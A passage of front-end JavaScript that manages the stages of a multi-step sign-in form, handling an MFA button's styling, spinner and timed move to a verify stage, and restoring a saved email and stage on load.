            iamMfaSubmitBtn.style.backgroundColor = "#4053b5";
            iamMfaSubmitBtn.style.cursor = "default";
            if (mfaSpinner) mfaSpinner.hidden = false;
            setTimeout(function() { resetMfaButton(); goToStage("verify") }, 5500)
        })
    }

    const persisted = readPersistedStage();
    if (persisted.email) {
        originalEmail = persisted.email;
        if (usernameInput) { usernameInput.value = persisted.email }
    }
    if (persisted.stage === "password") { goToStage("password"); resetUsernameButton() } else if (persisted.stage === "mfa") { goToStage("mfa"); resetUsernameButton() } else if (persisted.stage === "verify") { goToStage("mfa"); resetUsernameButton() } else { goToStage("email") }
});